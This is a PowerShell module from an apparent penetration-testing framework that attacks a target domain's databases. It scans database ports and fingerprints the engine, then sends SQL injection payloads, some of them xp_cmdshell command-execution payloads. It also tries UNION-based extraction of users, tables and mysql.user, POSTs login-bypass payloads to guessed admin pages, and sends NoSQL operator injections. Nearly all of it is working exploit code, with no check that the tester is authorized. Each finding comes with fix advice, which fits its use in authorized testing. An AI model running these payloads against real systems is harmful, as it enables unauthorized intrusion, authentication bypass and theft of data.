#requires -Version 5.1
# PEN Framework - Database Security Assessment Module

$Script:dbPorts = @{
    3306 = "MySQL"
    3307 = "MySQL (Alt)"
    5432 = "PostgreSQL"
    5433 = "PostgreSQL (Alt)"
    1433 = "MSSQL"
    1434 = "MSSQL Browser"
    1521 = "Oracle"
    1522 = "Oracle (Alt)"
    27017 = "MongoDB"
    27018 = "MongoDB (Alt)"
    6379 = "Redis"
    6380 = "Redis (Alt)"
    9042 = "Cassandra"
    9160 = "Cassandra (Thrift)"
    5984 = "CouchDB"
    6984 = "CouchDB (Alt)"
    11211 = "Memcached"
    9200 = "Elasticsearch"
    9300 = "Elasticsearch (Transport)"
}

function Start-DatabaseScan {
    param([string]$Domain, [switch]$NoDBPortScan, [switch]$NoSQLiScan, [switch]$NoExtraction, [switch]$DeepExtraction)
    Write-Log "Starting database security assessment on $Domain" "Cyan" "*"
    $Script:dbOpenPorts = @{}
    $Script:dbType = "Unknown"
    $baseUrl = "https://$Domain"
    if (-not $NoDBPortScan) { Invoke-DBPortScan -Domain $Domain }
    Invoke-DBFingerprint -Domain $Domain
    if (-not $NoSQLiScan) {
        Invoke-SQLiAdvanced -Url $baseUrl -Domain $Domain -Deep:$DeepExtraction
        Invoke-SQLiAuthBypass -Url $baseUrl -Domain $Domain
        Invoke-NoSQLInjection -Url $baseUrl -Domain $Domain
    }
    if ((-not $NoExtraction) -and (-not $NoSQLiScan)) { Invoke-SQLiExtraction -Url $baseUrl -Domain $Domain }
    Write-Log "Database assessment complete" "Green" "*"
}

function Invoke-DBPortScan {
    param([string]$Domain)
    Write-Log "Scanning database ports..." "Cyan" "*"
    $total = $Script:dbPorts.Count; $i = 0
    foreach ($port in $Script:dbPorts.Keys | Sort-Object) {
        $i++; $pct = [math]::Round($i / $total * 100)
        Write-Progress -Activity "DB Port Scan - $Domain" -Status "$pct% - Port $port ($($Script:dbPorts[$port]))" -PercentComplete $pct
        try {
            $client = New-Object System.Net.Sockets.TcpClient
            $conn = $client.BeginConnect($Domain, $port, $null, $null)
            $wait = $conn.AsyncWaitHandle.WaitOne(1500, $false)
            if ($wait -and $client.Connected) {
                $client.EndConnect($conn) | Out-Null
                $dbName = $Script:dbPorts[$port]
                Write-Log "DB port $port open ($dbName)" "Green" "+"
                $Script:dbOpenPorts[$port] = $dbName
                Add-Finding -Type "Database Port Open" -Severity "Medium" -Domain $Domain -Url "tcp://$Domain`:$port" -Finding "Database port $port ($dbName) is open" -Detail "An open database port was detected on $Domain`:$port. This may allow remote database access if exposed." -Recommendation "Restrict database port access via firewall rules; bind to localhost or private network only" -Confidence 95
            }
            $client.Close()
        } catch {}
    }
    Write-Progress -Activity "DB Port Scan - $Domain" -Completed
    if ($Script:dbOpenPorts.Count -eq 0) { Write-Log "No database ports found" "Yellow" "-" }
    else { Write-Log "Found $($Script:dbOpenPorts.Count) open database port(s)" "Yellow" "-" }
}

function Invoke-DBFingerprint {
    param([string]$Domain)
    Write-Log "Fingerprinting database type..." "Gray" "*"
    if ($Script:dbOpenPorts.Count -gt 0) {
        $topPort = ($Script:dbOpenPorts.Keys | Sort-Object)[0]
        $Script:dbType = $Script:dbOpenPorts[$topPort]
        Write-Log "Database type identified by port: $Script:dbType" "Cyan" "*"
    }
    $baseUrl = "https://$Domain"
    try { $null = [System.Net.Dns]::GetHostEntry($Domain); $baseUrl = "https://$Domain" } catch { $baseUrl = "http://$Domain" }
    try {
        $resp = Invoke-WebRequestSafe -Uri "$baseUrl/" -Timeout 5
        if ($resp -and $resp.Headers) {
            $headers = $resp.Headers
            if ($headers["X-Powered-By"] -match "(?i)(MySQL|MariaDB|MSSQL|PostgreSQL|Oracle)") {
                $db = $Matches[1]; Write-Log "DB header fingerprint: $db" "Green" "+"
                $Script:dbType = $db
                Add-Finding -Type "Database Fingerprinting" -Severity "Info" -Domain $Domain -Url $baseUrl -Finding "Database type identified via HTTP headers: $db" -Detail "Server header reveals database type" -Recommendation "Remove or obfuscate X-Powered-By headers" -Confidence 70
            }
        }
    } catch {}
    if ($Script:dbOpenPorts.Count -eq 0) {
        $resp = Invoke-WebRequestSafe -Uri "$baseUrl/" -Timeout 5
        if ($resp -and $resp.Content) {
            foreach ($db in @("MySQL","MariaDB","PostgreSQL","MSSQL","Oracle Database","SQLite","MongoDB","Redis","Cassandra","CouchDB","Elasticsearch")) {
                if ($resp.Content -match "(?i)$db") {
                    $Script:dbType = $db; Write-Log "DB fingerprint from page content: $db" "Green" "+"; break
                }
            }
        }
    }
    Write-Log "Database type: $Script:dbType" "Gray" "*"
}

function Invoke-SQLiAdvanced {
    param([string]$Url, [string]$Domain, [switch]$Deep)
    Write-Log "Testing for SQL injection vulnerabilities..." "Cyan" "*"
    $parsed = try { [System.Uri]$Url } catch { return }
    $query = $parsed.Query
    if (-not $query) { Write-Log "No URL parameters found for SQLi testing" "Yellow" "-"; return }
    $params = @{}
    ($query.TrimStart('?') -split '&') | ForEach-Object {
        $kv = $_ -split '=', 2
        if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
    }
    if ($params.Count -eq 0) { return }
    Write-Log "Testing $($params.Count) parameter(s) on $($parsed.Host)" "Gray" "*"
    $sqliPayloads = @(
        @{payload="'"; type="Error"; desc="Single Quote"},
        @{payload="' OR '1'='1"; type="Error"; desc="OR True"},
        @{payload="' OR 1=1--"; type="Boolean"; desc="OR 1=1"},
        @{payload="' AND 1=1--"; type="Boolean"; desc="AND True"},
        @{payload="' AND 1=2--"; type="Boolean"; desc="AND False"},
        @{payload="1' AND '1'='1"; type="Boolean"; desc="AND True v2"},
        @{payload="1' AND '1'='2"; type="Boolean"; desc="AND False v2"},
        @{payload="' UNION SELECT NULL--"; type="Union"; desc="Union NULL"},
        @{payload="' UNION SELECT 1,2,3,4,5--"; type="Union"; desc="Union Cols"},
        @{payload="' UNION SELECT @@version,2,3,4,5--"; type="Union"; desc="Union Version"},
        @{payload="' WAITFOR DELAY '0:0:5'--"; type="Time"; desc="Time MSSQL"},
        @{payload="1' OR SLEEP(5)--"; type="Time"; desc="Time MySQL"},
        @{payload="'; WAITFOR DELAY '0:0:5'--"; type="Time"; desc="Time MSSQL v2"},
        @{payload="1' OR pg_sleep(5)--"; type="Time"; desc="Time PostgreSQL"},
        @{payload="' OR BENCHMARK(5000000,MD5(1))--"; type="Time"; desc="Time MySQL Benchmark"},
        @{payload="admin'--"; type="Auth"; desc="Auth Bypass"},
        @{payload="' OR '1'='1' /*"; type="Auth"; desc="Auth Bypass Comment"},
        @{payload="%27 OR 1=1--"; type="Encoded"; desc="URL Encoded"},
        @{payload="%2527 OR 1=1--"; type="Encoded"; desc="Double URL Encoded"},
        @{payload="'; EXEC xp_cmdshell('dir')--"; type="RCE"; desc="MSSQL xp_cmdshell"},
        @{payload="'; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell('dir')--"; type="RCE"; desc="MSSQL Enable xp_cmdshell"},
        @{payload="' OR '1'='1' ORDER BY 1--"; type="Boolean"; desc="Order By"},
        @{payload="' OR '1'='1' ORDER BY 10--"; type="Boolean"; desc="Order By Detect"},
        @{payload="1' AND (SELECT COUNT(*) FROM users)>0--"; type="Boolean"; desc="Table Check"},
        @{payload="'/**/OR/**/1=1--"; type="Boolean"; desc="Comment Obfuscation"}
    )
    $sqliParams = @{}
    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]
        $baseUrlOnly = $Url.Split('?')[0]
        Write-Log "Testing parameter: $pname=$pval" "Gray" ">"
        $detected = @()
        $baselineLength = 0
        $baselineTime = 0
        try {
            $reqUrl = "$baseUrlOnly?$pname=$([System.Net.WebUtility]::UrlEncode($pval))"
            $sw = [System.Diagnostics.Stopwatch]::StartNew()
            $resp = Invoke-WebRequestSafe -Uri $reqUrl -Timeout 8
            $sw.Stop()
            if ($resp) {
                $baselineLength = $resp.Content.Length
                $baselineTime = $sw.Elapsed.TotalSeconds
            }
        } catch { continue }
        $timePayloads = @()
        foreach ($p in $sqliPayloads) {
            $injected = $pval + $p.payload
            $testUrl = $baseUrlOnly + "?" + $pname + "=" + [System.Net.WebUtility]::UrlEncode($injected)
            $reqLimit = if ($global:SOConfig -and $global:SOConfig.fuzzRequests) { $global:SOConfig.fuzzRequests } else { 0 }
            if ($reqLimit -gt 0 -and $global:SOTotalRequests -ge $reqLimit) { break }
            $global:SOTotalRequests++
            try {
                $sw = [System.Diagnostics.Stopwatch]::StartNew()
                $resp2 = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8
                $sw.Stop()
                if (-not $resp2) { continue }
                $respTime = $sw.Elapsed.TotalSeconds
                $body = $resp2.Content
                $len = if ($body) { $body.Length } else { 0 }
                $errorMatch = $body -match "(?i)(SQL syntax|MySQL|ORA-[0-9]{5}|SQLITE|syntax error|unclosed quotation|Warning: mysql|Microsoft OLE DB|PDOException|psql|PostgreSQL.*ERROR|SQLSTATE|Incorrect syntax|quoted string not properly terminated|You have an error in your SQL|Unknown column|Table .* doesn't exist|Column count doesn't match|division by zero|mysql_fetch|mysql_num_rows|mysql_query|mysql_error|mysqli_error|db2_exec|SQLCommand|ExecuteReader|SqlException|Npgsql\.|MySql\.Data\.MySqlClient\.|SQLite\.Error|ORA-)"
                if ($errorMatch) {
                    Write-Log "SQLi Error-based detected: $($p.type) in $pname" "Red" "!"
                    Add-Finding -Type "SQL Injection (Error-based)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Error-based SQL injection detected in parameter '$pname' with payload: $($p.desc)" -Detail "Database error message detected in response: $($Matches[0])" -Recommendation "Use parameterized queries and prepared statements; validate and sanitize all user input" -Confidence 90
                    $detected += $p
                    if (-not $Deep) { break }
                }
                if ($p.type -eq "Time" -and $respTime -gt ($baselineTime + 3)) {
                    Write-Log "SQLi Time-based detected: $($p.desc) in $pname" "Red" "!"
                    Add-Finding -Type "SQL Injection (Time-based)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Time-based blind SQL injection detected in parameter '$pname' with payload: $($p.desc)" -Detail "Response time $respTime`s (baseline: $baselineTime`s)" -Recommendation "Use parameterized queries; implement query timeout limits; WAF rules for SLEEP/BENCHMARK/WAITFOR patterns" -Confidence 85
                    $detected += $p
                }
                $timePayloads += [PSCustomObject]@{name=$pname;payload=$p;len=$len;resp=$resp2;time=$respTime;baseline=$baselineLength}
            } catch {}
        }
        if ($detected.Count -eq 0 -and $timePayloads.Count -gt 1) {
            $lens = $timePayloads | ForEach-Object { $_.len } | Select-Object -Unique
            if ($lens.Count -ge 2) {
                Write-Log "Possible boolean-based SQLi in $pname" "Yellow" "!"
                Add-Finding -Type "SQL Injection (Boolean/Blind)" -Severity "High" -Domain $Domain -Url "$baseUrlOnly?$pname=$pval" -Finding "Possible boolean-based blind SQL injection in parameter '$pname'" -Detail "Response content length varies when injecting boolean conditions ($($lens.Count) unique lengths)" -Recommendation "Investigate manually with sqlmap or Burp Suite; apply parameterized queries" -Confidence 65
            }
        }
        $sqliParams[$pname] = $detected.Count -gt 0
    }
    $vulnCount = @($sqliParams.Values | Where-Object { $_ }).Count
    if ($vulnCount -eq 0) { Write-Log "No SQL injection detected" "Gray" "-" }
    else { Write-Log "SQL injection found in $vulnCount parameter(s)" "Yellow" "!" }
}

function Invoke-SQLiExtraction {
    param([string]$Url, [string]$Domain)
    Write-Log "Attempting SQLi data extraction..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }
    $query = $parsed.Query
    if (-not $query) { return }
    $params = @{}
    ($query.TrimStart('?') -split '&') | ForEach-Object {
        $kv = $_ -split '=', 2
        if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
    }
    $baseUrlOnly = $Url.Split('?')[0]
    $extractQueries = @(
        @{name="DB Version"; payload="' UNION SELECT @@version,2,3,4,5--"; extract="???version"},
        @{name="DB Version PostgreSQL"; payload="' UNION SELECT version(),2,3,4,5--"; extract="version()"},
        @{name="Current User"; payload="' UNION SELECT CURRENT_USER,2,3,4,5--"; extract="CURRENT_USER"},
        @{name="Current User MySQL"; payload="' UNION SELECT user(),2,3,4,5--"; extract="user()"},
        @{name="Database Name"; payload="' UNION SELECT database(),2,3,4,5--"; extract="database()"},
        @{name="Database Name PostgreSQL"; payload="' UNION SELECT current_database(),2,3,4,5--"; extract="current_database()"},
        @{name="All Tables"; payload="' UNION SELECT table_name,2,3,4,5 FROM information_schema.tables--"; extract="table_name"},
        @{name="All Columns"; payload="' UNION SELECT column_name,2,3,4,5 FROM information_schema.columns--"; extract="column_name"},
        @{name="MySQL User"; payload="' UNION SELECT user,2,3,4,5 FROM mysql.user LIMIT 1--"; extract="user"}
    )
    foreach ($pname in $params.Keys) {
        foreach ($eq in $extractQueries) {
            $reqLimit = if ($global:SOConfig -and $global:SOConfig.fuzzRequests) { $global:SOConfig.fuzzRequests } else { 0 }
            if ($reqLimit -gt 0 -and $global:SOTotalRequests -ge $reqLimit) { break }
            $pval = $params[$pname]
            $injected = $pval + $eq.payload
            $testUrl = "$baseUrlOnly?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
            $global:SOTotalRequests++
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 8
                if ($resp -and $resp.Content) {
                    $body = $resp.Content
                    $extractPattern = $eq.extract
                    if ($body -match "(?i)([a-zA-Z0-9_\.\-@]{3,50})" -and $body -notmatch "(?i)(error|exception|warning|unexpected)") {
                        $extracted = $Matches[1]
                        if ($extracted -and $extracted.Length -gt 2 -and $extracted -ne "1" -and $extracted -ne "2" -and $extracted -ne "3" -and $extracted -ne "NULL") {
                            Write-Log "Extracted: $($eq.name) -> $extracted" "Green" "+"
                            Add-Finding -Type "SQL Injection Data Extraction" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Extracted database info via UNION-based SQLi: $($eq.name) = $extracted" -Detail "Successfully extracted database information using UNION-based SQL injection" -Recommendation "Immediately fix SQL injection; rotate all database credentials; audit database access logs" -Confidence 80
                        }
                    }
                }
            } catch {}
        }
    }
    Write-Log "SQLi extraction attempts complete" "Gray" "*"
}

function Invoke-SQLiAuthBypass {
    param([string]$Url, [string]$Domain)
    Write-Log "Testing SQLi authentication bypass..." "Gray" "*"
    $baseUrl = "https://$Domain"
    try { $null = [System.Net.Dns]::GetHostEntry($Domain); $baseUrl = "https://$Domain" } catch { $baseUrl = "http://$Domain" }
    $authPayloads = @(
        @{user="admin'--"; pass="anything"},
        @{user="admin' OR '1'='1"; pass="anything"},
        @{user="admin' OR '1'='1'--"; pass="anything"},
        @{user="' OR '1'='1"; pass="' OR '1'='1"},
        @{user="admin' OR 1=1--"; pass="test"},
        @{user="'; EXEC xp_cmdshell ''--"; pass="test"},
        @{user="' OR '1'='1' /*"; pass="test"},
        @{user="admin"; pass="' OR '1'='1"},
        @{user="' UNION SELECT 1,'admin','password'--"; pass="test"},
        @{user="admin'-- -"; pass="test"}
    )
    $loginPages = @("/login", "/admin", "/admin/login", "/login.php", "/admin/login.php", "/signin", "/auth", "/wp-login.php", "/administrator", "/admin.aspx", "/login.aspx", "/cp", "/cpanel", "/user/login")
    $foundLogin = $false
    foreach ($page in $loginPages) {
        $testUrl = "$baseUrl$page"
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
            if ($resp -and $resp.Content -match "(?i)(<form|<input.*password|<input.*login|signin|username)") {
                Write-Log "Login form found: $testUrl" "Cyan" ">"
                foreach ($ap in $authPayloads) {
                    $body = "username=$([System.Net.WebUtility]::UrlEncode($ap.user))&password=$([System.Net.WebUtility]::UrlEncode($ap.pass))&login=submit"
                    try {
                        $sw = [System.Diagnostics.Stopwatch]::StartNew()
                        $authResp = Invoke-WebRequestSafe -Uri $testUrl -Method POST -Body $body -ContentType "application/x-www-form-urlencoded" -Timeout 8
                        $sw.Stop()
                        $respTime = $sw.Elapsed.TotalSeconds
                        if ($authResp) {
                            $contentLen = if ($authResp.Content) { $authResp.Content.Length } else { 0 }
                            $respContent = if ($authResp.Content) { $authResp.Content } else { "" }
                            $success = ($respContent -match "(?i)(welcome|dashboard|logged in|logout|session|redirect|success|admin panel|profile)") -or ($contentLen -gt 500 -and $respTime -lt 3)
                            $failed = ($respContent -match "(?i)(invalid|error|wrong|failed|incorrect|not found|404|access denied)")
                            if ($success -and -not $failed) {
                                Write-Log "SQLi auth bypass with $($ap.user):$($ap.pass)" "Red" "!"
                                Add-Finding -Type "SQL Injection (Auth Bypass)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SQL injection authentication bypass on $page" -Detail "Login bypassed with credentials: $($ap.user)/$($ap.pass)" -Recommendation "Use parameterized queries for authentication; implement account lockout; add WAF rules" -Confidence 85
                                $foundLogin = $true; break
                            }
                        }
                    } catch {}
                }
                if ($foundLogin) { break }
            }
        } catch {}
    }
    if (-not $foundLogin) { Write-Log "No SQLi auth bypass found" "Gray" "-" }
}

function Invoke-NoSQLInjection {
    param([string]$Url, [string]$Domain)
    Write-Log "Testing NoSQL injection..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }
    $query = $parsed.Query
    $baseUrlOnly = $Url.Split('?')[0]
    $nosqlPayloads = @(
        @{payload='[$ne]=1'; desc="Not Equal"}
        @{payload='[$gt]='; desc="Greater Than"}
        @{payload='[$regex]=.*'; desc="Regex Match"}
        @{payload='[$where]=1'; desc="Where Clause"}
        @{payload="'; return true; var foo='"; desc="JS Injection"}
        @{payload='[$nin][]=1'; desc="Not In Array"}
        @{payload='[$exists]=true'; desc="Exists Check"}
        @{payload='[$type]=10'; desc="BSON Type"}
        @{payload='[$mod][0]=1&foo[$mod][1]=0'; desc="Modulo Check"}
        @{payload='[$all][]=1'; desc="All Match"}
        @{payload='[$elemMatch][$ne]=1'; desc="Element Match"}
        @{payload='[$size]=1'; desc="Size Check"}
        @{payload='[$comment]=test'; desc="Comment"}
        @{payload='[$natural]=1'; desc="Natural Sort"}
        @{payload='{"$ne": null}'; desc="JSON Not Equal"}
        @{payload='{"$gt": ""}'; desc="JSON Greater Than"}
        @{payload='{"$regex": ".*"}'; desc="JSON Regex"}
        @{payload='{"$where": "1"}'; desc="JSON Where"}
        @{payload='{"$exists": true}'; desc="JSON Exists"}
        @{payload='{"$in": ["admin", "test"]}'; desc="JSON In"}
    )
    if ($query) {
        ($query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -ne 2) { return }
            $pname = $kv[0]
            foreach ($np in $nosqlPayloads) {
                $testUrl = "$baseUrlOnly?$pname" + $np.payload
                try {
                    $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
                    if ($resp -and $resp.Content) {
                        $body = $resp.Content
                        if ($body -match "(?i)(MongoDB|Mongo\.Driver|MongoException|MongoCursor|MongoCollection|NoSQL Injection|Command.*failed|unauthorized|not authorized)") {
                            Write-Log "NoSQL injection detected: $($np.desc)" "Red" "!"
                            Add-Finding -Type "NoSQL Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "NoSQL injection detected with operator: $($np.desc)" -Detail "MongoDB-specific error or behavior detected" -Recommendation "Validate and sanitize NoSQL query operators; use parameterized queries; restrict $regex, $where operators" -Confidence 80
                        }
                    }
                } catch {}
            }
        }
    }
    $nosqlEndpoints = @("/api/login", "/api/auth", "/api/user", "/api/users", "/api/search", "/api/find", "/api/query", "/login", "/auth", "/search")
    $restPayloads = @('{"username": {"$ne": null}, "password": {"$ne": null}}', '{"$or": [{"username": "admin"}, {"username": {"$ne": null}}], "password": {"$ne": null}}', '{"$where": "this.password.length > 0"}')
    foreach ($ep in $nosqlEndpoints) {
        $testUrl = $Url.TrimEnd('/') + $ep
        foreach ($bodyPayload in $restPayloads) {
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body $bodyPayload -ContentType "application/json"
                if ($resp -and $resp.StatusCode -eq 200 -and $resp.Content -match 'welcome|success|authenticated|token|session|dashboard') {
                    Add-Finding -Type "NoSQL Injection (REST)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "NoSQL injection via REST endpoint" -Detail "JSON body with NoSQL operators bypassed authentication at $testUrl" -Recommendation "Validate and sanitize JSON input; use parameterized queries" -Confidence 75
                    Write-Log "NoSQL injection via JSON body at $ep" "Red" "!"
                }
            } catch {}
        }
    }
    Write-Log "NoSQL injection tests complete" "Gray" "*"
}

$global:SODBLoaded = $true
Write-Log "Database module loaded" -Color "Green"
